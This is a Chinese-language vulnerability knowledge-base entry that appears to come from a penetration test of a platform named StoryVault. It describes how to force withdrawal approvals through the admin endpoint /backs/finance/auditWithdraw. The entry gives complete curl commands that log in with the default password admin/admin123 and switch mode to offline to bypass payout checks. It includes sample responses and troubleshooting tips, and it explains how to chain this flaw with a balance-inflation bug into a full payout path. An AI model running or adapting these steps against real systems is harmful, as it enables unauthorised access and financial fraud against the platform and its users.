# StoryVault 后台 /backs/finance/auditWithdraw 提现审核状态机可被直接放行

> 同产品另两条独立原语：
> - `storyvault-管理后台-thinkphp-登录接口-backs-login-dologin-弱口令-admin`（KB id=530）：弱口令取得会话（本条的前置）
> - `storyvault-backs-user-adjustbalance-arbitrary-withdraw-balan`（KB id=535）：登录后直接调高用户可提现余额（造提现单的上游）
>
> 本条只讲**提现单审核状态机**这一个写操作：把 status=0 的单推到 status=1。

## 1. 漏洞本质

提现审核接口 `/backs/finance/auditWithdraw` 是「状态推进 + 外部代付」耦合在同一个 POST 里的实现：

- 服务端只校验后台会话（谁登录了都行），不校验操作人角色、不做二次校验、不做金额复核、无幂等保护
- `status` 与 `mode` 全部由客户端提交，`mode` 决定走线上代付还是仅改状态
- 线上代付（`mode=online`）依赖供应商商户出款钱包，余额不足时整笔被拒并回滚（status 回 0）
- 换成 `mode=offline`（通过但不打款）即绕过外部约束，状态机照常推进

结果：一张等待审核的提现单被完整"审核通过"，审计字段（audit_time / audit_admin_id / audit_remark / total_withdraw）一并落库，用户侧资金流水同步展示为已通过。

## 2. 前置条件

- 目标 443 可达；DNS 不通或需固定源站时用 `curl --resolve <host>:443:<源站IP> --noproxy '*'`
- 后台超管会话：默认口令 `admin/admin123`，无验证码、无 2FA（见 KB 530）
- 请求必须带正确 `Host` 且走 https（80 会 301）
- 已存在一张 `status=0` 的提现单（从后台列表取其 **记录 id**，不是 order_no）

## 3. 完整复现（每步都有回显）

```bash
IP=<源站IP>; HOST=www.storyvault.vip
H="--resolve $HOST:443:$IP --noproxy *"

# 3.1 登录
curl -ski $H -X POST "https://$HOST/backs/login/doLogin" \
  -d 'username=admin&password=admin123'
# HTTP/1.1 200
# Set-Cookie: PHPSESSID=<REDACTED>
# {"code":200,"msg":"登录成功"}

# 3.2 基线：记录审核前原值
curl -sk $H -b 'PHPSESSID=<REDACTED>' \
  "https://$HOST/backs/finance/withdraws?_json=1&pageSize=50"
# {"code":200,"data":{"list":[{"id":1,"order_no":"WD2026110323051502899",
#   "status":0,"audit_time":null,"total_withdraw":"30.000000", ...}]}}

# 3.3 online：线上代付被外部账户余额挡住，整笔回滚
curl -sk $H -b 'PHPSESSID=<REDACTED>' \
  -X POST "https://$HOST/backs/finance/auditWithdraw" \
  -d 'id=1&status=1&mode=online&remark=audit-online-test'
# {"code":400,"msg":"DogPay 代付被拒：Insufficient pay wallet balance or transaction fee./出款钱包资产或手续费不足"}
# 回读：status 仍为 0  ← 证明失败即回滚，不是部分成功

# 3.4 offline：通过但不打款，状态机直接放行
curl -sk $H -b 'PHPSESSID=<REDACTED>' \
  -X POST "https://$HOST/backs/finance/auditWithdraw" \
  -d 'id=1&status=1&mode=offline&remark=audit-offline'
# {"code":200,"msg":"通过成功"}

# 3.5 后台侧回读：审计字段全部落库
curl -sk $H -b 'PHPSESSID=<REDACTED>' \
  "https://$HOST/backs/finance/withdraws?_json=1&pageSize=50"
# id=1, status=1, audit_remark="audit-offline",
# audit_time="2026-11-03 23:12:44", audit_admin_id=1, total_withdraw="30.000000"

# 3.6 用户侧回读：状态机对外可见
curl -sk -H 'Authorization: Bearer <用户JWT>' \
  "https://$HOST/api/wallet/withdrawLogs"
# {"code":200,"data":{"list":[{"order_no":"WD2026110323051502899",
#   "status":1,"audit_time":"2026-11-03 23:12:44"}]}}
```

## 4. 判据表

| 层 | 成立判据 |
|---|---|
| 接口层 | `POST /backs/finance/auditWithdraw` → 200 `{"code":200,"msg":"通过成功"}` |
| 后台层 | `/backs/finance/withdraws?_json=1` 中该单 `status: 0 → 1`，`audit_time` 非空、`audit_admin_id` 已写 |
| 用户层 | `/api/wallet/withdrawLogs` 同 order_no 的 `status=1` 且 `audit_time` 回显 |
| 资金层（可选） | 审核前记录 `withdraw_balance` / `frozen` / `fundLog` 前后值；offline 放行后 `frozen` 不应异常、不得重复扣款 |
| 结论 | 后台 + 用户侧双向一致才算状态机真实流转；仅接口回包 200 不能定论 |

## 5. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 302 回登录页 | PHPSESSID 未带 / 被顶号 / 会话绑出口 IP；固定出口重新登录 |
| `code:400` 参数错误 | `id` 传成了 `order_no`/`uid`；或 `mode` 枚举值不对（先抓后台页面或前端 JS 确认真实枚举表） |
| online 一直报余额不足 | 外部代付商户账户问题，不要反复打；直接切 offline 验证状态机本身 |
| offline 返回成功但列表 status 未变 | 审核表与列表不同源或有缓存；换用户侧 `/api/wallet/withdrawLogs` 交叉确认 |
| 提示无权限 / 需要审批 | 该实例接入了审批流或 CSRF token；先 GET 列表页取 token 再提交 |
| 审核后用户侧看不到 | 两套库不同步；等写同步或用业务侧流水接口复核 |

## 6. 影响与注意

- 提现审核状态机是资金出款的前置闸门。可绕过审核 = 平台方失去对出款的人工控制；若线上代付通道可用（商户钱包有余额），同一请求会直接触发真实打款。
- 与 KB 535（任意调高可提现余额）串联即为完整链路：**改余额 → 用户提交提现单 → 后台 offline/online 放行 → 出款**。
- 属于功能级越权（只验会话不验操作）叠加业务逻辑缺陷（status/mode 客户端可控、无二次校验、无金额复核、无幂等）。
- 验证纪律：先用最小金额、先存基线，只做一次状态流转，不要反复提交或继续触发真实代付；验证后与授权方约定冲正。
